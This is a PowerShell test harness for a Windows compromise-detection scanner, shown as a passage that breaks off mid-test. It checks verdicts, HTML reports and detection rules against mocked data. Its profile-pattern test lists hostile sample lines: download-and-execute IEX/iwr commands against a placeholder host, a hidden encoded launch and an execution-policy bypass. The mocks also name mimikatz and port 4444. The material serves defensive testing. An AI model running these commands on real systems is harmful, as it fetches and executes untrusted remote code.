<#
.SYNOPSIS
    Test harness for Am I Hacked — creates safe mock IOCs and validates detection.
.DESCRIPTION
    Drops harmless artifacts that should trigger specific findings, runs AmIHacked.ps1
    with -ExportJson, then validates the JSON output contains expected findings.
    All artifacts are cleaned up after the test.
.NOTES
    Run from the repo root: .\tests\Invoke-MockScan.ps1
    Requires: PowerShell 5.1+. Some tests require Administrator.
#>

[CmdletBinding()]
param(
    [switch]$KeepArtifacts
)

$ErrorActionPreference = "Stop"
$script:TestsPassed = 0
$script:TestsFailed = 0
$script:CleanupActions = [System.Collections.ArrayList]::new()

$repoRoot = Split-Path $PSScriptRoot -Parent

function Write-TestHeader { param([string]$Name)
    Reset-TestFunction
    Write-Host "`n  ── TEST: $Name " -ForegroundColor Cyan -NoNewline
    Write-Host "─" * (50 - $Name.Length) -ForegroundColor DarkCyan
}

function Reset-TestFunction {
    <#
        Mocks are functions defined in this file. Each section starts with them removed and with the real lib\ and
        modules\ functions in place, so a mock (or a function a section removed) never carries over into the next one.
        Module-qualified cmdlets: a section may have mocked Get-ChildItem or Get-Item.
    #>
    if (-not $script:RealFunctions) { return }
    foreach ($fn in @(Microsoft.PowerShell.Management\Get-ChildItem Function: | Where-Object { $_.ScriptBlock.File -eq $script:HarnessPath -and $_.Name -notin $script:HarnessFunctions })) {
        Microsoft.PowerShell.Management\Remove-Item -LiteralPath "Function:\$($fn.Name)"
    }
    foreach ($name in @($script:RealFunctions.Keys)) {
        if (-not (Microsoft.PowerShell.Management\Get-Item -LiteralPath "Function:\$name" -ErrorAction SilentlyContinue)) {
            Microsoft.PowerShell.Management\Set-Item -Path "Function:script:$name" -Value $script:RealFunctions[$name]
        }
    }
}

function Assert-FindingExists {
    param(
        [object[]]$Findings,
        [string]$TitlePattern,
        [string]$TestName
    )
    $match = $Findings | Where-Object { $_.Title -match $TitlePattern }
    if ($match) {
        Write-Host "  [PASS] $TestName" -ForegroundColor Green
        $script:TestsPassed++
    } else {
        Write-Host "  [FAIL] $TestName — no finding matching '$TitlePattern'" -ForegroundColor Red
        $script:TestsFailed++
    }
}

function Assert-FindingCount {
    param(
        [object[]]$Findings,
        [string]$Category,
        [int]$MinCount,
        [string]$TestName
    )
    $count = @($Findings | Where-Object { $_.Category -eq $Category }).Count
    if ($count -ge $MinCount) {
        Write-Host "  [PASS] $TestName ($count findings in '$Category')" -ForegroundColor Green
        $script:TestsPassed++
    } else {
        Write-Host "  [FAIL] $TestName — expected >= $MinCount in '$Category', got $count" -ForegroundColor Red
        $script:TestsFailed++
    }
}

# ── Setup: Create mock artifacts ─────────────────────────────────────────────

Write-Host "`n  ╔══════════════════════════════════════════╗" -ForegroundColor Magenta
Write-Host "  ║   Am I Hacked? — Test Harness            ║" -ForegroundColor Magenta
Write-Host "  ╚══════════════════════════════════════════╝" -ForegroundColor Magenta

$testTempDir = Join-Path $env:TEMP "AmIHacked_Test_$(Get-Random)"
New-Item -ItemType Directory -Path $testTempDir -Force | Out-Null
$script:CleanupActions.Add({ Remove-Item $testTempDir -Recurse -Force -ErrorAction SilentlyContinue }) | Out-Null

try {
    # ── Unit tests (no scan needed) ──────────────────────────────────────────────

    function Assert-True {
        param([bool]$Condition, [string]$TestName, [string]$FailDetail = "")
        if ($Condition) {
            Write-Host "  [PASS] $TestName" -ForegroundColor Green
            $script:TestsPassed++
        } else {
            Write-Host "  [FAIL] $TestName$(if ($FailDetail) { " — $FailDetail" })" -ForegroundColor Red
            $script:TestsFailed++
        }
    }

    . "$repoRoot\lib\Helpers.ps1"
    . "$repoRoot\lib\Response.ps1"
    . "$repoRoot\lib\Evidence.ps1"
    . "$repoRoot\lib\ReportGenerator.ps1"
    # Helpers used by only one module live in that module file: load every module for the unit tests
    foreach ($moduleFile in Get-ChildItem "$repoRoot\modules" -Filter "Check-*.ps1") { . $moduleFile.FullName }
    $script:HarnessPath = $PSCommandPath
    $script:HarnessFunctions = @(Get-ChildItem Function: | Where-Object { $_.ScriptBlock.File -eq $script:HarnessPath } | ForEach-Object Name)
    $script:RealFunctions = @{}
    foreach ($fn in @(Get-ChildItem Function: | Where-Object { "$($_.ScriptBlock.File)" -like "$repoRoot\lib\*" -or "$($_.ScriptBlock.File)" -like "$repoRoot\modules\*" })) {
        $script:RealFunctions[$fn.Name] = $fn.ScriptBlock
    }
    # Every scan below uses this config, never config\config.json: a developer's API keys, suppressions and
    # trust lists would change what the scans find
    $testConfigPath = Join-Path $testTempDir "test-config.json"
    $testConfig = Get-Content "$repoRoot\config\config.example.json" -Raw | ConvertFrom-Json
    $testConfig.Suppressions = @()
    $testConfig | ConvertTo-Json -Depth 10 | Set-Content -LiteralPath $testConfigPath -Encoding UTF8
    # TEMP can be an 8.3 path (GitHub runners use C:\Users\RUNNER~1); findings report long paths, so tests use the long form
    $testTempDir = (Get-LongPath $testTempDir).TrimEnd('\')

    Write-TestHeader "Scan Verdict"
    Assert-True ((Get-ScanVerdict -Critical 0 -Warning 0).Verdict -eq "CLEAN" -and (Get-ScanVerdict -Critical 0 -Warning 0).ExitCode -eq 0) "No findings and no check errors is CLEAN (exit 0)"
    Assert-True ((Get-ScanVerdict -Critical 0 -Warning 1).Verdict -eq "CAUTION" -and (Get-ScanVerdict -Critical 0 -Warning 4).Verdict -eq "SUSPICIOUS") "1 warning is CAUTION, 4 warnings are SUSPICIOUS"
    Assert-True ((Get-ScanVerdict -Critical 0 -Warning 0 -CheckErrorCount 1).Verdict -eq "INCOMPLETE" -and (Get-ScanVerdict -Critical 0 -Warning 5 -CheckErrorCount 1).ExitCode -eq 3) "A check that could not run makes the scan INCOMPLETE (exit 3), never CLEAN"
    Assert-True ((Get-ScanVerdict -Critical 1 -Warning 0 -CheckErrorCount 2).ExitCode -eq 2) "CRITICAL findings still win over check errors (exit 2)"
    $incompleteReport = Join-Path $testTempDir "unit_incomplete.html"
    Generate-HtmlReport -Findings ([System.Collections.ArrayList]::new()) -SystemInfo @{ ComputerName = "UNIT"; UserName = "unit"; Domain = "unit"; OSVersion = "unit"; OSBuild = "0"; PSVersion = "5.1"; IsAdmin = $false; ScanTime = (Get-Date) } `
        -OutputFile $incompleteReport -Duration ([timespan]::FromSeconds(1)) -Version "test" `
        -CheckErrors @([PSCustomObject]@{ Module = "Unit"; Check = "Unit inventory"; Reason = "<b>boom</b>" }) | Out-Null
    $incompleteHtml = Get-Content $incompleteReport -Raw
    Assert-True ($incompleteHtml -match 'data-verdict="INCOMPLETE"' -and $incompleteHtml -notmatch 'appears clean' -and $incompleteHtml -match 'Unit inventory' -and $incompleteHtml -notmatch '<b>boom') "Report with a failed check shows INCOMPLETE and lists the check (escaped)"

    Write-TestHeader "Unique Directories"
    $udDir = Join-Path $testTempDir "Unique Folder Name"
    New-Item -ItemType Directory -Path $udDir -Force | Out-Null
    $udShort = try { (New-Object -ComObject Scripting.FileSystemObject).GetFolder($udDir).ShortPath } catch { $udDir }
    $udList = @(Get-UniqueDirectory @($udDir, $udDir.ToUpperInvariant(), "$udDir\", $udShort, (Join-Path $testTempDir "missing")))
    # The test folder itself may sit under an 8.3 TEMP (CI runners use C:\Users\RUNNER~1), so compare with its long form
    Assert-True ($udList.Count -eq 1 -and $udList[0] -eq (Get-LongPath $udDir).TrimEnd('\') -and $udList[0] -notmatch '~\d') "Get-UniqueDirectory returns one long path for long, upper-case, trailing-slash and 8.3 spellings" "$($udList -join ' | ') (short: $udShort)"
    $rootList = @(Get-UniqueDirectory @("$env:SystemDrive\"))
    Assert-True ($rootList.Count -eq 1 -and $rootList[0] -eq "$env:SystemDrive\") "Get-UniqueDirectory keeps a drive root as X:\ (not the drive-relative X:)" ($rootList -join " | ")
    $tempPair = @(Get-UniqueDirectory @($env:TEMP, "$env:LOCALAPPDATA\Temp"))
    $sameTemp = ((Get-LongPath $env:TEMP).TrimEnd('\') -eq (Get-LongPath "$env:LOCALAPPDATA\Temp").TrimEnd('\'))
    Assert-True ((-not $sameTemp) -or $tempPair.Count -eq 1) "TEMP and LOCALAPPDATA\Temp are scanned once when they are the same folder" ($tempPair -join " | ")

    Write-TestHeader "Known User Folders"
    $knownDesktop = [Environment]::GetFolderPath("Desktop")
    $deskList = @(Get-UserFolder Desktop)
    Assert-True ((-not $knownDesktop -or -not (Test-Path $knownDesktop)) -or ($deskList -contains (Get-LongPath $knownDesktop).TrimEnd('\'))) "Get-UserFolder Desktop includes the Known Folder (OneDrive-redirected) location" (($deskList -join " | "))
    $profileDocs = "$env:USERPROFILE\Documents"
    Assert-True ((-not (Test-Path $profileDocs)) -or (@(Get-UserFolder Documents) -contains (Get-LongPath $profileDocs).TrimEnd('\'))) "Get-UserFolder Documents still includes the profile default folder"

    Write-TestHeader "32-bit Host Relaunch"
    Assert-True ($null -eq (Get-Native64Host -Is64BitOS $true -Is64BitProcess $true) -and $null -eq (Get-Native64Host -Is64BitOS $false -Is64BitProcess $false)) "No relaunch for a 64-bit host or a 32-bit OS"
    Assert-True ((Get-Native64Host -Is64BitOS $true -Is64BitProcess $false -Edition "Desktop") -like "*\Sysnative\WindowsPowerShell\v1.0\powershell.exe") "A 32-bit Windows PowerShell relaunches through Sysnative"
    $argList = @(ConvertTo-ArgumentList ([ordered]@{ OutputPath = "C:\r x"; SkipModules = @("Network", "Accounts"); Modules = @(); Offline = [switch]$true; Redact = [switch]$false }))
    Assert-True (($argList -join "|") -eq "-OutputPath|C:\r x|-SkipModules|Network,Accounts|-Offline") "Bound parameters become a -File argument list (arrays joined, empty and false values dropped)" ($argList -join "|")

    Write-TestHeader "Baseline File Round-Trip"
    $rtFile = Join-Path $testTempDir "roundtrip.json"
    $rtName = "T" + [char]0x00E2 + "che planifi" + [char]0x00E9 + "e"
    [System.IO.File]::WriteAllText($rtFile, (@{ Timestamp = "2026-01-02T03:04:05.0000000Z"; Name = $rtName } | ConvertTo-Json), [System.Text.UTF8Encoding]::new($false))
    Assert-True ((Read-JsonFile $rtFile).Name -eq $rtName) "A UTF-8 file without BOM (as PowerShell 7 writes it) keeps non-ASCII names when read"
    $savedCulture = [System.Threading.Thread]::CurrentThread.CurrentCulture
    try {
        [System.Threading.Thread]::CurrentThread.CurrentCulture = [System.Globalization.CultureInfo]::GetCultureInfo("de-DE")
        $rtExpected = [datetime]::Parse("2026-01-02T03:04:05.0000000Z", [Globalization.CultureInfo]::InvariantCulture, [Globalization.DateTimeStyles]::RoundtripKind)
        $rtOk = ((ConvertTo-BaselineDate "2026-01-02T03:04:05.0000000Z") -eq $rtExpected -and (ConvertTo-BaselineDate $rtExpected) -eq $rtExpected -and $null -eq (ConvertTo-BaselineDate "not a date"))
    } finally {
        [System.Threading.Thread]::CurrentThread.CurrentCulture = $savedCulture
    }
    Assert-True $rtOk "Baseline timestamps parse the same under de-DE, from an ISO string or an already-parsed DateTime"

    Write-TestHeader "Date Formatting"
    $fmtDate = [datetime]::new(2026, 3, 4, 5, 6, 7, [DateTimeKind]::Local)
    $savedCulture = [System.Threading.Thread]::CurrentThread.CurrentCulture
    try {
        [System.Threading.Thread]::CurrentThread.CurrentCulture = [System.Globalization.CultureInfo]::GetCultureInfo("de-DE")
        $fmtText = Format-Timestamp $fmtDate
        $exported = ConvertTo-ExportValue @{ When = $fmtDate; List = @($fmtDate, 3); Obj = [PSCustomObject]@{ At = $fmtDate; N = 1 } }
    } finally {
        [System.Threading.Thread]::CurrentThread.CurrentCulture = $savedCulture
    }
    Assert-True ($fmtText -like "2026-03-04 05:06:07 *") "Format-Timestamp gives yyyy-MM-dd HH:mm:ss under any culture" $fmtText
    $iso = $fmtDate.ToString("o")
    Assert-True ($exported.When -eq $iso -and $exported.List[0] -eq $iso -and $exported.List[1] -eq 3 -and $exported.Obj.At -eq $iso -and $exported.Obj.N -eq 1) "ConvertTo-ExportValue turns nested dates into ISO strings and keeps other values"

    Write-TestHeader "Progress Bar Bounds"
    $savedTotal = $script:ModuleTotal; $savedIndex = $script:ModuleIndex
    $script:ModuleTotal = 2; $script:ModuleIndex = 0
    $progressError = $null
    try {
        foreach ($n in 1..4) { Write-Section "Unit section $n" 6>$null }
        Write-SectionEnd 6>$null
    } catch { $progressError = $_ }
    $script:ModuleTotal = $savedTotal; $script:ModuleIndex = $savedIndex
    Assert-True ($null -eq $progressError) "More sections than the module total do not throw" "$progressError"

    Write-TestHeader "Report Under Turkish Locale"
    $trFindings = [System.Collections.ArrayList]::new()
    $trFindings.Add([PSCustomObject]@{ Severity = "CRITICAL"; Category = "Unit"; Title = "t"; Description = "d"; Remediation = "r"; Details = $null; MITRE = @() }) | Out-Null
    $trReport = Join-Path $testTempDir "unit_tr.html"
    $savedCulture = [System.Threading.Thread]::CurrentThread.CurrentCulture
    try {
        [System.Threading.Thread]::CurrentThread.CurrentCulture = [System.Globalization.CultureInfo]::GetCultureInfo("tr-TR")
        Generate-HtmlReport -Findings $trFindings -SystemInfo @{ ComputerName = "U"; UserName = "u"; Domain = "u"; OSVersion = "u"; OSBuild = "0"; PSVersion = "5.1"; IsAdmin = $false; ScanTime = (Get-Date) } `
            -OutputFile $trReport -Duration ([timespan]::FromSeconds(1)) -Version "test" | Out-Null
    } finally {
        [System.Threading.Thread]::CurrentThread.CurrentCulture = $savedCulture
    }
    Assert-True ((Get-Content $trReport -Raw) -match 'class="finding finding-critical" data-severity="critical"') "Severity classes stay ASCII under the tr-TR culture"

    Write-TestHeader "Report Verdict With One Critical"
    $unitFindings = [System.Collections.ArrayList]::new()
    $unitFindings.Add([PSCustomObject]@{ Severity = "CRITICAL"; Category = "Unit"; Title = "Unit critical"; Description = "d"; Remediation = "r"; Details = $null; MITRE = @("T1059") }) | Out-Null
    $unitFindings.Add([PSCustomObject]@{ Severity = "INFO"; Category = "Unit"; Title = "Unit info <b>markup</b>"; Description = "d"; Remediation = "r"; Details = $null; MITRE = @("T1059") }) | Out-Null
    $unitReport = Join-Path $testTempDir "unit_report.html"
    Generate-HtmlReport -Findings $unitFindings -SystemInfo @{ ComputerName = "UNIT"; UserName = "unit"; Domain = "unit"; OSVersion = "unit"; OSBuild = "0"; PSVersion = "5.1"; IsAdmin = $false; ScanTime = (Get-Date) } `
        -OutputFile $unitReport -Duration ([timespan]::FromSeconds(1)) -Version "test" | Out-Null
    $unitHtml = Get-Content $unitReport -Raw
    Assert-True ($unitHtml -match 'data-verdict="COMPROMISED" data-critical="1"') "Single CRITICAL finding yields COMPROMISED verdict and count 1" "report verdict banner: $([regex]::Match($unitHtml, 'data-verdict="[^"]*" data-critical="[^"]*"').Value)"
    $externalLoads = [regex]::Matches($unitHtml, '(@import|src=|<link)[^>]*https?://') | ForEach-Object { $_.Value }
    Assert-True (@($externalLoads).Count -eq 0 -and $unitHtml -match "Content-Security-Policy") "Report loads no external resources and sets a CSP" (@($externalLoads) -join ", ")
    Assert-True ($unitHtml.Contains("Unit info &lt;b&gt;markup&lt;/b&gt;") -and -not $unitHtml.Contains("<b>markup</b>")) "Finding titles are HTML-encoded in the report"

    Write-TestHeader "PowerShell Profile Patterns"
    . "$repoRoot\modules\Check-DefenseEvasion.ps1"
    $benignProfiles = @(
        'oh-my-posh init pwsh --config "$env:POSH_THEMES_PATH\theme.omp.json" | Invoke-Expression',
        'Invoke-Expression (&starship init powershell)',
        'Invoke-Expression (& { (zoxide init powershell | Out-String) })',
        'Set-Location "$HOME\Downloads"',
        'Set-PSReadLineOption -HistorySaveStyle SaveIncrementally # hidden history'
    )
    $maliciousProfiles = @(
        'IEX (New-Object Net.WebClient).DownloadString("http://x/a.ps1")',
        'Start-Process powershell -WindowStyle Hidden -ArgumentList "-enc AAAA"',
        '[Convert]::FromBase64String($s)',
        'powershell -ep bypass -file c:\x.ps1',
        'iex (iwr http://x/a)',
        'zoxide init powershell | Out-String | iex; iex (iwr x)'
    )
    $fp = @($benignProfiles | Where-Object { @(Get-ProfileSuspiciousPattern $_).Count -gt 0 })
    $fn = @($maliciousProfiles | Where-Object { @(Get-ProfileSuspiciousPattern $_).Count -eq 0 })
    Assert-True ($fp.Count -eq 0) "Prompt-tool init lines and plain words are not flagged in profiles" ($fp -join " | ")
    Assert-True ($fn.Count -eq 0) "Download, decode, hidden-window and bypass code in profiles is still flagged" ($fn -join " | ")

    Write-TestHeader "Processes Detections"
    . "$repoRoot\modules\Check-Processes.ps1"
    $savedProcCfg = $script:Config
    $script:Config = Get-DefaultConfig
    $script:Config.ServiceWhitelist = @("allowedsvc")
    $pt = (Get-Date).AddHours(-1)
    $tempExe = Join-Path $env:TEMP "dropper.exe"
    $script:MockProcs = @(
        [PSCustomObject]@{ ProcessId = 10; ParentProcessId = 1; Name = "WINWORD.EXE"; ExecutablePath = "C:\Office\WINWORD.EXE"; CommandLine = "winword"; CreationDate = $pt }
        [PSCustomObject]@{ ProcessId = 11; ParentProcessId = 10; Name = "PowerShell.exe"; ExecutablePath = "C:\PS\powershell.exe"; CommandLine = "powershell"; CreationDate = $pt.AddMinutes(1) }
        [PSCustomObject]@{ ProcessId = 12; ParentProcessId = 1; Name = "explorer.exe"; ExecutablePath = "C:\Win\explorer.exe"; CommandLine = "explorer"; CreationDate = $pt }
        [PSCustomObject]@{ ProcessId = 13; ParentProcessId = 12; Name = "powershell.exe"; ExecutablePath = "C:\PS\powershell.exe"; CommandLine = "powershell"; CreationDate = $pt.AddMinutes(1) }
        [PSCustomObject]@{ ProcessId = 20; ParentProcessId = 1; Name = "mimikatz.exe"; ExecutablePath = "C:\Tools\mimikatz.exe"; CommandLine = "m"; CreationDate = $pt }
        [PSCustomObject]@{ ProcessId = 21; ParentProcessId = 1; Name = "mimikatz2.exe"; ExecutablePath = "C:\Tools\mimikatz2.exe"; CommandLine = "m"; CreationDate = $pt }
        [PSCustomObject]@{ ProcessId = 30; ParentProcessId = 1; Name = "fakesvc.exe"; ExecutablePath = "C:\X\fakems.exe"; CommandLine = "f"; CreationDate = $pt }
        [PSCustomObject]@{ ProcessId = 31; ParentProcessId = 1; Name = "fakesvc.exe"; ExecutablePath = "C:\X\fakems.exe"; CommandLine = "f"; CreationDate = $pt }
        [PSCustomObject]@{ ProcessId = 32; ParentProcessId = 1; Name = "vendor.exe"; ExecutablePath = "C:\X\vendor.exe"; CommandLine = "v"; CreationDate = $pt }
        [PSCustomObject]@{ ProcessId = 33; ParentProcessId = 1; Name = "noinfo.exe"; ExecutablePath = "C:\X\noinfo.exe"; CommandLine = "n"; CreationDate = $pt }
        [PSCustomObject]@{ ProcessId = 40; ParentProcessId = 1; Name = "dropper.exe"; ExecutablePath = $tempExe; CommandLine = "d"; CreationDate = $pt }
    )
    $script:MockSvcs = @(
        [PSCustomObject]@{ Name = "usersvc"; DisplayName = "User Svc"; PathName = "C:\Users\bob\AppData\x.exe"; StartName = "LocalSystem" }
        [PSCustomObject]@{ Name = "allowedsvc"; DisplayName = "Allowed"; PathName = "C:\Users\bob\AppData\y.exe"; StartName = "LocalSystem" }
        [PSCustomObject]@{ Name = "goodsvc"; DisplayName = "Good"; PathName = "C:\Windows\System32\svchost.exe -k x"; StartName = "LocalSystem" }
    )
    $script:MockSigs = @{ "C:\X\fakems.exe" = "NotSigned"; "C:\X\vendor.exe" = "NotSigned"; "C:\X\noinfo.exe" = "NotSigned"; $tempExe = "NotSigned" }
    $script:MockVer = @{ "C:\X\fakems.exe" = [PSCustomObject]@{ CompanyName = "Microsoft Corporation"; OriginalFilename = "x.exe" }; "C:\X\vendor.exe" = [PSCustomObject]@{ CompanyName = "Contoso"; OriginalFilename = "vendor.exe" } }
    function Get-CimInstance { [CmdletBinding()] param([Parameter(Position = 0)][string]$ClassName) if ($ClassName -eq "Win32_Process") { $script:MockProcs } elseif ($ClassName -eq "Win32_Service") { $script:MockSvcs } }
    function Get-FileSignature { param([string]$FilePath) [PSCustomObject]@{ Status = $(if ($script:MockSigs.ContainsKey($FilePath)) { $script:MockSigs[$FilePath] } else { "Valid" }); SignerCertificate = $null } }
    function Get-FileVersionInfo { param([string]$FilePath) $script:MockVer[$FilePath] }
    $script:Findings = [System.Collections.ArrayList]::new()
    try { Invoke-ProcessesChecks *> $null } finally { Remove-Item Function:\Get-CimInstance, Function:\Get-FileSignature, Function:\Get-FileVersionInfo }
    $pf = { param($r) @($script:Findings | Where-Object { $_.RuleId -eq $r }) }
    $chains = @(& $pf "AIH-PROC-SUSPICIOUS-CHAIN")
    Assert-True ($chains.Count -eq 1 -and $chains[0].Severity -eq "CRITICAL" -and $chains[0].Key -eq "WINWORD.EXE|PowerShell.exe") "winword -> powershell is one CRITICAL chain (case-insensitive); explorer -> powershell is not" (($chains | ForEach-Object Key) -join ", ")
    $tools = @(& $pf "AIH-PROC-ATTACK-TOOL")
    Assert-True ($tools.Count -eq 1 -and $tools[0].Key -eq "mimikatz.exe") "mimikatz.exe is an attack tool; mimikatz2.exe is not" (($tools | ForEach-Object Key) -join ", ")
    $unsigned = @(& $pf "AIH-PROC-UNSIGNED")
    $sevOf = { param($k) @($unsigned | Where-Object { $_.Key -eq $k } | ForEach-Object Severity) -join "," }
    Assert-True ((& $sevOf "C:\X\fakems.exe") -eq "CRITICAL" -and @($unsigned | Where-Object { $_.Key -eq "C:\X\fakems.exe" -and $_.Description -match "possible impersonation" }).Count -eq 1) "An unsigned process claiming a trusted company is one CRITICAL finding (duplicates merged) marked as possible impersonation"
    Assert-True ((& $sevOf "C:\X\vendor.exe") -eq "WARNING" -and (& $sevOf "C:\X\noinfo.exe") -eq "CRITICAL") "Unsigned with untrusted version info is WARNING; unsigned with no version info is CRITICAL"
    $tempHits = @(& $pf "AIH-PROC-RUNNING-FROM-TEMP")
    Assert-True ($tempHits.Count -eq 1 -and $tempHits[0].Severity -eq "CRITICAL") "An unsigned, untrusted process running from TEMP is CRITICAL"
    $svcHits = @(& $pf "AIH-PROC-SERVICE-USER-DIR")
    Assert-True ($svcHits.Count -eq 1 -and $svcHits[0].Key -eq "usersvc") "A service binary in a user folder is CRITICAL unless the service is whitelisted" (($svcHits | ForEach-Object Key) -join ", ")
    $script:Config = $savedProcCfg

    Write-TestHeader "Network Detections"
    . "$repoRoot\modules\Check-Network.ps1"
    $savedNetCfg = $script:Config; $savedOffline = $script:OfflineMode
    $script:Config = Get-DefaultConfig
    $script:Config.TrustedIPs = @("198.51.100.9", "192.0.2.0/24")
    $script:Config.TrustedPorts = @(7777)
    $script:Config.AbuseIPDBKey = "test-key"
    $script:Config.AbuseIPDBMaxChecks = 3
    $mkConn = { param($ip, $port, $n) foreach ($i in 1..$n) { [PSCustomObject]@{ State = "Established"; RemoteAddress = $ip; RemotePort = $port; LocalAddress = "10.0.0.2"; LocalPort = 51000 + $i; OwningProcess = 900 } } }
    $script:MockConns = @(
        & $mkConn "203.0.113.7" 443 5      # 5 connections: high count
        & $mkConn "203.0.113.8" 443 4      # 4: below the threshold
        & $mkConn "203.0.113.9" 23 1       # uncommon remote port
        & $mkConn "10.0.0.5" 23 5          # private: ignored
        & $mkConn "198.51.100.9" 23 5      # trusted exact
        & $mkConn "192.0.2.44" 23 5        # trusted CIDR
    )
    $script:MockListen = @(
        [PSCustomObject]@{ State = "Listen"; LocalAddress = "0.0.0.0"; LocalPort = 4444; OwningProcess = 900 }
        [PSCustomObject]@{ State = "Listen"; LocalAddress = "::"; LocalPort = 4444; OwningProcess = 900 }
        [PSCustomObject]@{ State = "Listen"; LocalAddress = "0.0.0.0"; LocalPort = 6123; OwningProcess = 900 }
        [PSCustomObject]@{ State = "Listen"; LocalAddress = "127.0.0.1"; LocalPort = 6124; OwningProcess = 900 }
        [PSCustomObject]@{ State = "Listen"; LocalAddress = "0.0.0.0"; LocalPort = 7777; OwningProcess = 902 }
        [PSCustomObject]@{ State = "Listen"; LocalAddress = "0.0.0.0"; LocalPort = 8080; OwningProcess = 900 }
        [PSCustomObject]@{ State = "Listen"; LocalAddress = "192.168.1.20"; LocalPort = 6125; OwningProcess = 900 }
        [PSCustomObject]@{ State = "Listen"; LocalAddress = "0.0.0.0"; LocalPort = 5985; OwningProcess = 4 }
    )
    $script:AbuseScores = @{ "203.0.113.7" = 49; "203.0.113.8" = 50; "203.0.113.9" = 80 }
    $script:AbuseCalls = 0
    function Get-NetTCPConnection { [CmdletBinding()] param([string]$State) if ($State -eq "Listen") { $script:MockListen } else { $script:MockConns } }
    function Get-CimInstance { [CmdletBinding()] param([Parameter(Position = 0)][string]$ClassName) if ($ClassName -eq "Win32_Process") { [PSCustomObject]@{ ProcessId = 902; Name = "signed.exe"; ExecutablePath = (Join-Path $env:ProgramFiles "Vendor\signed.exe") }; [PSCustomObject]@{ ProcessId = 900; Name = "agent.exe"; ExecutablePath = "C:\X\agent.exe" } } }
    function Resolve-DnsName { [CmdletBinding()] param([Parameter(Position = 0)]$Name, [switch]$DnsOnly, [switch]$QuickTimeout) }
    function Get-DnsClientServerAddress { [CmdletBinding()] param() [PSCustomObject]@{ InterfaceAlias = "Ethernet"; ServerAddresses = @("203.0.113.53", "8.8.8.8") }; [PSCustomObject]@{ InterfaceAlias = "Wi-Fi"; ServerAddresses = @("203.0.113.53", "fe80::1") } }
    function Get-NetFirewallProfile { [CmdletBinding()] param() [PSCustomObject]@{ Name = "Domain"; Enabled = $true }; [PSCustomObject]@{ Name = "Public"; Enabled = $false } }
    function Get-FileSignature { param([string]$FilePath) [PSCustomObject]@{ Status = $(if ($FilePath -like "$env:ProgramFiles*") { "Valid" } else { "NotSigned" }); SignerCertificate = $null } }
    function Invoke-RestMethod { [CmdletBinding()] param($Uri, $Headers, $Method, $Body, [int]$TimeoutSec) $script:AbuseCalls++; [PSCustomObject]@{ data = [PSCustomObject]@{ abuseConfidenceScore = $script:AbuseScores[$Body.ipAddress]; totalReports = 3; isp = "x"; countryCode = "XX" } } }
    try {
        $script:OfflineMode = $false
        $script:Findings = [System.Collections.ArrayList]::new()
        Invoke-NetworkChecks *> $null
        $onlineFindings = @($script:Findings); $onlineCalls = $script:AbuseCalls
        $script:OfflineMode = $true; $script:AbuseCalls = 0
        $script:Findings = [System.Collections.ArrayList]::new()
        Invoke-NetworkChecks *> $null
        $offlineCalls = $script:AbuseCalls
    } finally {
        Remove-Item Function:\Get-NetTCPConnection, Function:\Get-CimInstance, Function:\Resolve-DnsName, Function:\Get-DnsClientServerAddress, Function:\Get-NetFirewallProfile, Function:\Invoke-RestMethod, Function:\Get-FileSignature
        . "$repoRoot\lib\Helpers.ps1"
        $script:Config = $savedNetCfg; $script:OfflineMode = $savedOffline
    }
    $nf = { param($r) @($onlineFindings | Where-Object { $_.RuleId -eq $r }) }
    $high = @(& $nf "AIH-NET-HIGH-CONNECTION-COUNT")
    Assert-True ($high.Count -eq 1 -and $high[0].Key -eq "203.0.113.7" -and $high[0].Severity -eq "WARNING") "5 connections to one public IP is a WARNING; 4 is not; private and trusted IPs are ignored" (($high | ForEach-Object Key) -join ", ")
    $ports = @(& $nf "AIH-NET-UNCOMMON-REMOTE-PORT")
    Assert-True ($ports.Count -eq 1 -and $ports[0].Key -like "*203.0.113.9:23") "A connection to remote port 23 is flagged; 443, private and trusted IPs are not" (($ports | ForEach-Object Key) -join ", ")
    $listen = @(& $nf "AIH-NET-UNUSUAL-LISTENER")
    $l4444 = @($listen | Where-Object { $_.Key -like "4444|*" })
    Assert-True ($l4444.Count -eq 1 -and $l4444[0].Severity -eq "CRITICAL" -and ((@("$($l4444[0].Details.LocalAddresses)" -split ", " | Sort-Object) -join ",") -eq "::,0.0.0.0") -and
                 @($listen | Where-Object { $_.Key -like "6123|*" -and $_.Severity -eq "WARNING" }).Count -eq 1 -and
                 @($listen | Where-Object { $_.Key -like "6124|*" -or $_.Key -like "7777|*" }).Count -eq 0 -and
                 @($listen | Where-Object { $_.Key -eq "8080|agent.exe" }).Count -eq 1 -and @($listen | Where-Object { $_.Key -eq "6125|agent.exe" }).Count -eq 1) "Listeners: backdoor port CRITICAL (0.0.0.0 and :: merged), others WARNING including a LAN-address bind and a common port held by an unsigned program; loopback and a trusted port held by a signed installed program ignored" (($listen | ForEach-Object { "$($_.Key)=$($_.Severity)" }) -join ", ")
    Assert-True (@(& $nf "AIH-NET-REMOTE-ACCESS-LISTENER" | Where-Object { $_.Key -eq "5985" -and $_.Severity -eq "WARNING" }).Count -eq 1) "A WinRM listener on 5985 is reported"
    $dnsF = @(& $nf "AIH-NET-UNUSUAL-DNS-SERVER")
    Assert-True ($dnsF.Count -eq 1 -and $dnsF[0].Key -eq "203.0.113.53" -and $dnsF[0].Description -match "Ethernet" -and $dnsF[0].Description -match "Wi-Fi") "An unknown DNS server on two adapters is one finding naming both; known and link-local servers are not" (($dnsF | ForEach-Object Key) -join ", ")
    Assert-True (@(& $nf "AIH-NET-FIREWALL-DISABLED" | Where-Object { $_.Key -eq "Public" -and $_.Severity -eq "CRITICAL" }).Count -eq 1) "A disabled firewall profile is CRITICAL"
    $mal = @(& $nf "AIH-NET-MALICIOUS-IP")
    Assert-True ((($mal | Sort-Object Key | ForEach-Object { "$($_.Key)=$($_.Severity)" }) -join ",") -eq "203.0.113.8=WARNING,203.0.113.9=CRITICAL" -and $onlineCalls -eq 3) "AbuseIPDB scores 49/50/80 give nothing/WARNING/CRITICAL" (($mal | ForEach-Object { "$($_.Key)=$($_.Severity)" }) -join ",")
    Assert-True ($offlineCalls -eq 0) "-Offline makes no AbuseIPDB calls"

    Write-TestHeader "Parent Process And PID Reuse"
    . "$repoRoot\modules\Check-Processes.ps1"
    $t0 = Get-Date
    $realParent = [PSCustomObject]@{ ProcessId = 10; Name = "winword.exe"; CreationDate = $t0.AddMinutes(-5) }
    $reused = [PSCustomObject]@{ ProcessId = 11; Name = "winword.exe"; CreationDate = $t0.AddMinutes(5) }
    $childA = [PSCustomObject]@{ ProcessId = 20; ParentProcessId = 10; Name = "powershell.exe"; CreationDate = $t0 }
